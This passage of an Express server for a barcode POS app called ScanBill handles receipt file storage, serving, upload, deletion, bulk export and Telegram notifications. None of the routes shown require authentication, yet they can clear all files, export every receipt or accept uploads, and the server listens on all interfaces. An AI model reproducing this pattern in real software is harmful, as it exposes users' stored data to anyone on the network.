    if (host) return `${proto}://${host}`;
  }

  const localIp = getLocalIpAddress();
  return `http://${localIp}:${PORT}`;
}

// ==================== FILE DIRECTORY & STORAGE API ==================== //

// Save receipt to storage directory + send Telegram notification with directory link
app.post('/api/storage/save-receipt', async (req, res) => {
  try {
    const { receipt, imageBase64, storageGranted } = req.body;
    if (!receipt) {
      return res.status(400).json({ success: false, error: 'Receipt payload required' });
    }

    const receiptNum = (receipt.receiptNumber || `SS${Date.now()}`).replace('#', '');
    const pngFilename = `receipt-${receiptNum}.png`;
    const jsonFilename = `receipt-${receiptNum}.json`;

    // Save PNG image to storage directory if base64 provided
    if (imageBase64) {
      const base64Data = imageBase64.replace(/^data:image\/\w+;base64,/, '');
      fs.writeFileSync(path.join(STORAGE_DIR, pngFilename), Buffer.from(base64Data, 'base64'));
    }

    // Save JSON metadata to storage directory
    const savedReceipt = {
      ...receipt,
      storageSavedAt: new Date().toISOString(),
      storageAccessGranted: !!storageGranted
    };
    fs.writeFileSync(path.join(STORAGE_DIR, jsonFilename), JSON.stringify(savedReceipt, null, 2));

    // Also update main receipts registry
    const receipts = readJson(RECEIPTS_FILE, []);
    const idx = receipts.findIndex(r => r.id === receipt.id || r.receiptNumber === receipt.receiptNumber);
    if (idx >= 0) receipts[idx] = savedReceipt;
    else receipts.unshift(savedReceipt);
    writeJson(RECEIPTS_FILE, receipts);

    // Telegram Notification with Direct Manage Directory Link
    const config = getConfig();
    const token = config.telegram?.botToken;
    const chatId = config.telegram?.chatId;
    const publicUrl = getPublicBaseUrl(req);
    const directoryUrl = `${publicUrl}/files`;

    if (token && chatId) {
      const store = config.store || {};
      const currency = store.currencySymbol || '₹';
      const telegramMsg = `📁 <b>STORAGE ACCESS GRANTED & RECEIPT SAVED</b>\n\n` +
        `🧾 <b>Receipt:</b> #${receiptNum}\n` +
        `🏪 <b>Store:</b> ${store.name || 'ScanBill'}\n` +
        `💰 <b>Amount:</b> ${currency}${parseFloat(receipt.grandTotal || 0).toFixed(2)}\n` +
        `💾 <b>Device Storage:</b> Access Granted (Saved to Storage)\n` +
        `📂 <b>Stored File:</b> <code>${pngFilename}</code>\n` +
        `🕒 <b>Time:</b> ${new Date().toLocaleString()}\n\n` +
        `🗂️ <b>FILE DIRECTORY MANAGER:</b>\n` +
        `Manage, preview, download, or delete stored files from your cloud directory:\n` +
        `👉 <a href="${directoryUrl}">${directoryUrl}</a>`;

      try {
        if (imageBase64 && config.telegram?.sendReceiptImage !== false) {
          const caption = `📁 <b>Receipt #${receiptNum} Saved</b> | Total: <b>${currency}${parseFloat(receipt.grandTotal || 0).toFixed(2)}</b>\nManage files: ${directoryUrl}`;
          await sendTelegramPhoto(token, chatId, imageBase64, caption);
        }
        await sendTelegramMessage(token, chatId, telegramMsg);
      } catch (tgErr) {
        console.warn('Telegram storage alert warning:', tgErr.message);
      }
    }

    res.json({
      success: true,
      message: 'Receipt saved to storage directory and Telegram link dispatched!',
      filename: pngFilename,
      downloadUrl: `/api/storage/files/${pngFilename}`,
      directoryUrl: directoryUrl
    });
  } catch (err) {
    console.error('Storage save receipt error:', err.message);
    res.status(500).json({ success: false, error: err.message });
  }
});

// List all files in storage directory
app.get('/api/storage/files', (req, res) => {
  try {
    if (!fs.existsSync(STORAGE_DIR)) {
      fs.mkdirSync(STORAGE_DIR, { recursive: true });
    }

    const filenames = fs.readdirSync(STORAGE_DIR);
    let totalSizeBytes = 0;

    const files = filenames.map(name => {
      const filePath = path.join(STORAGE_DIR, name);
      const stat = fs.statSync(filePath);
      totalSizeBytes += stat.size;

      const ext = path.extname(name).replace('.', '').toLowerCase();
      const isImg = ['png', 'jpg', 'jpeg', 'webp', 'svg'].includes(ext);
      
      let metadata = null;
      let receiptNumber = null;
      let grandTotal = null;
      let barcode = null;

      // If JSON file, try to parse receipt info
      if (ext === 'json') {
        try {
          const content = JSON.parse(fs.readFileSync(filePath, 'utf-8'));
          metadata = content;
          receiptNumber = (content.receiptNumber || '').replace('#', '');
          grandTotal = content.grandTotal;
          barcode = content.primaryBarcode || (content.items && content.items[0] && content.items[0].barcode);
        } catch (e) {}
      } else {
        // If image file, see if matching JSON exists
        const matchName = name.replace(/\.[^/.]+$/, '');
        const companionJson = path.join(STORAGE_DIR, `${matchName}.json`);
        if (fs.existsSync(companionJson)) {
          try {
            const content = JSON.parse(fs.readFileSync(companionJson, 'utf-8'));
            receiptNumber = (content.receiptNumber || '').replace('#', '');
            grandTotal = content.grandTotal;
            barcode = content.primaryBarcode;
          } catch (e) {}
        } else {
          const m = name.match(/receipt-([A-Za-z0-9]+)/i);
          if (m) receiptNumber = m[1];
        }
      }

      return {
        filename: name,
        name: path.parse(name).name,
        extension: ext,
        sizeBytes: stat.size,
        formattedSize: formatBytes(stat.size),
        createdAt: stat.birthtime || stat.mtime,
        modifiedAt: stat.mtime,
        isImage: isImg,
        downloadUrl: `/api/storage/files/${encodeURIComponent(name)}`,
        previewUrl: `/api/storage/files/${encodeURIComponent(name)}`,
        receiptNumber: receiptNumber,
        grandTotal: grandTotal,
        barcode: barcode,
        metadata: metadata
      };
    });

    // Sort newest modified first
    files.sort((a, b) => new Date(b.modifiedAt) - new Date(a.modifiedAt));

    res.json({
      success: true,
      count: files.length,
      totalSizeBytes,
      formattedTotalSize: formatBytes(totalSizeBytes),
      files
    });
  } catch (err) {
    console.error('Storage files error:', err.message);
    res.status(500).json({ success: false, error: err.message });
  }
});

// Download / Serve single file
app.get('/api/storage/files/:filename', (req, res) => {
  const filename = path.basename(req.params.filename);
  const filePath = path.join(STORAGE_DIR, filename);

  if (!fs.existsSync(filePath)) {
    return res.status(404).json({ success: false, error: 'File not found' });
  }

  res.sendFile(filePath);
});

// Delete file from storage
app.delete('/api/storage/files/:filename', (req, res) => {
  try {
    const filename = path.basename(req.params.filename);
    const filePath = path.join(STORAGE_DIR, filename);

    if (!fs.existsSync(filePath)) {
      return res.status(404).json({ success: false, error: 'File not found' });
    }

    fs.unlinkSync(filePath);

    // Also delete matching json or png companion if exists
    const ext = path.extname(filename);
    const base = filename.replace(ext, '');
    const companion = ext === '.png' ? `${base}.json` : `${base}.png`;
    const companionPath = path.join(STORAGE_DIR, companion);
    if (fs.existsSync(companionPath)) {
      try { fs.unlinkSync(companionPath); } catch (e) {}
    }

    res.json({ success: true, message: `File "${filename}" deleted successfully` });
  } catch (err) {
    res.status(500).json({ success: false, error: err.message });
  }
});

// Upload file to storage
app.post('/api/storage/upload', (req, res) => {
  try {
    const { filename, fileData } = req.body;
    if (!filename || !fileData) {
      return res.status(400).json({ success: false, error: 'Filename and fileData required' });
    }

    const safeName = path.basename(filename).replace(/[^a-zA-Z0-9._-]/g, '_');
    const base64Data = fileData.replace(/^data:[^;]+;base64,/, '');
    const buffer = Buffer.from(base64Data, 'base64');

    fs.writeFileSync(path.join(STORAGE_DIR, safeName), buffer);

    res.json({ success: true, message: 'File uploaded successfully', filename: safeName });
  } catch (err) {
    res.status(500).json({ success: false, error: err.message });
  }
});

// Send specific file to Telegram
app.post('/api/storage/send-file-telegram', async (req, res) => {
  try {
    const { filename } = req.body;
    if (!filename) return res.status(400).json({ success: false, error: 'Filename required' });

    const safeName = path.basename(filename);
    const filePath = path.join(STORAGE_DIR, safeName);
    if (!fs.existsSync(filePath)) {
      return res.status(404).json({ success: false, error: 'File not found' });
    }

    const config = getConfig();
    const token = config.telegram?.botToken;
    const chatId = config.telegram?.chatId;
    if (!token || !chatId) {
      return res.status(400).json({ success: false, error: 'Telegram bot not configured' });
    }

    const ext = path.extname(safeName).toLowerCase();
    const publicUrl = getPublicBaseUrl(req);
    const directoryUrl = `${publicUrl}/files`;

    if (['.png', '.jpg', '.jpeg', '.webp'].includes(ext)) {
      const buffer = fs.readFileSync(filePath);
      const base64 = buffer.toString('base64');
      const caption = `📁 <b>File:</b> <code>${safeName}</code>\n🗂️ <b>Directory:</b> <a href="${directoryUrl}">${directoryUrl}</a>`;
      await sendTelegramPhoto(token, chatId, `data:image/png;base64,${base64}`, caption);
    } else {
      const content = fs.readFileSync(filePath, 'utf-8');
      const msg = `📁 <b>FILE DISPATCH: ${safeName}</b>\n\n` +
        `<pre><code>${content.substring(0, 3000)}</code></pre>\n\n` +
        `🗂️ <b>Directory:</b> <a href="${directoryUrl}">${directoryUrl}</a>`;
      await sendTelegramMessage(token, chatId, msg);
    }

    res.json({ success: true, message: `File "${safeName}" sent to Telegram!` });
  } catch (err) {
    res.status(500).json({ success: false, error: err.message });
  }
});

// Clear directory
app.post('/api/storage/clear', (req, res) => {
  try {
    const files = fs.readdirSync(STORAGE_DIR);
    for (const f of files) {
      fs.unlinkSync(path.join(STORAGE_DIR, f));
    }
    res.json({ success: true, message: 'All files cleared from directory' });
  } catch (err) {
    res.status(500).json({ success: false, error: err.message });
  }
});

// Export all storage files as single JSON package
app.get('/api/storage/export-all', (req, res) => {
  try {
    const files = fs.readdirSync(STORAGE_DIR);
    const exportBundle = {
      exportDate: new Date().toISOString(),
      fileCount: files.length,
      files: {}
    };

    for (const f of files) {
      const ext = path.extname(f).toLowerCase();
      const content = fs.readFileSync(path.join(STORAGE_DIR, f));
      if (ext === '.json') {
        try {
          exportBundle.files[f] = JSON.parse(content.toString('utf-8'));
        } catch (e) {
          exportBundle.files[f] = content.toString('utf-8');
        }
      } else {
        exportBundle.files[f] = `data:image/png;base64,${content.toString('base64')}`;
      }
    }

    res.setHeader('Content-Disposition', `attachment; filename="scanbill-storage-export-${Date.now()}.json"`);
    res.setHeader('Content-Type', 'application/json');
    res.send(JSON.stringify(exportBundle, null, 2));
  } catch (err) {
    res.status(500).json({ success: false, error: err.message });
  }
});

// Web Routes to serve Directory Manager
app.get(['/files', '/manage-directory', '/storage', '/gallery'], (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'files.html'));
});

// Start HTTP Server
const localIp = getLocalIpAddress();
http.createServer(app).listen(PORT, '0.0.0.0', () => {
  console.log(`====================================================`);
  console.log(`  🚀 ScanBill - Barcode & Telegram POS Server`);
  console.log(`  🌐 Local HTTP:    http://localhost:${PORT}`);
  console.log(`  📱 Mobile HTTP:   http://${localIp}:${PORT}`);
  
  // Start HTTPS if certificates exist
  const certPath = path.join(SSL_DIR, 'cert.pem');
  const keyPath = path.join(SSL_DIR, 'key.pem');
  if (fs.existsSync(certPath) && fs.existsSync(keyPath)) {
    try {
      const sslOptions = {
        key: fs.readFileSync(keyPath),
        cert: fs.readFileSync(certPath)
      };
      https.createServer(sslOptions, app).listen(HTTPS_PORT, '0.0.0.0', () => {
        console.log(`  🔒 Mobile HTTPS:  https://${localIp}:${HTTPS_PORT} (Camera Enabled)`);
        console.log(`====================================================`);
      });
    } catch (e) {
      console.warn('HTTPS startup error:', e.message);
    }
  } else {
    console.log(`====================================================`);
  }
});
